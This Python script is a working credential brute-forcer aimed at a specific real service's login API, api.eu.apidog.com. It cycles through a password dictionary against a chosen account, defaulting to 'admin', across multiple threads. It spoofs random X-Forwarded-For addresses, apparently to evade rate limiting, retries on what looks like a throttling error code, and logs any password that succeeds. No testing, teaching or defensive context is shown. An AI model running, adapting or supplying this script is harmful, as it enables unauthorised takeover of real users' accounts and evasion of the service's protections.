import requests,json,random,time,sys,threading,os
USER=sys.argv[1] if len(sys.argv)>1 else 'admin'
DICT=sys.argv[2] if len(sys.argv)>2 else 'dict.txt'
THREADS=int(sys.argv[3]) if len(sys.argv)>3 else 3
START=int(sys.argv[4]) if len(sys.argv)>4 else 0
MAXN=int(sys.argv[5]) if len(sys.argv)>5 else 100000
U='https://api.eu.apidog.com/api/v1/system/user-login'
pws=[l.rstrip('\n') for l in open(DICT,encoding='utf-8') if l.strip()]
todo=list(enumerate(pws))
todo=todo[START:START+MAXN]
lock=threading.Lock(); idx={'i':0}; done={'n':0}; hit=[]
logf=open('brute_%s.log'%USER,'a')
def xff(): return '10.%d.%d.%d'%(random.randint(1,254),random.randint(1,254),random.randint(1,254))
def worker(wid):
    s=requests.Session(); s.trust_env=False
    while True:
        with lock:
            if idx['i']>=len(todo) or hit: return
            j=idx['i']; idx['i']+=1
        i,pw=todo[j]
        for attempt in range(3):
            try:
                r=s.post(U,headers={'X-Forwarded-For':xff(),'Content-Type':'application/json'},data=json.dumps({'account':USER,'username':USER,'password':pw}),timeout=20)
                txt=r.text
                if r.status_code==200 or ('accessToken' in txt) or ('401001' not in txt and '401007' not in txt and '422001' not in txt):
                    with lock:
                        hit.append({'idx':i,'password':pw,'status':r.status_code,'body':txt[:500]})
                        logf.write('HIT %s %s %s\n'%(i,pw,txt[:300])); logf.flush()
                    print('HIT!!!',i,repr(pw),r.status_code,txt[:300],flush=True)
                    return
                if '401007' in txt:
                    time.sleep(0.2); continue
                with lock:
                    done['n']+=1
                    if done['n']%100==0:
                        print('progress %d/%d last=%s'%(done['n'],len(todo),pw),flush=True)
                break
            except Exception as e:
                time.sleep(0.4)
        time.sleep(0.10)
ts=[threading.Thread(target=worker,args=(k,),daemon=True) for k in range(THREADS)]
for t in ts: t.start()
for t in ts: t.join()
if hit: print('RESULT HIT',json.dumps(hit,ensure_ascii=False)); sys.exit(0)
else: print('RESULT NONE tested=%d/%d'%(done['n'],len(todo))); sys.exit(1)
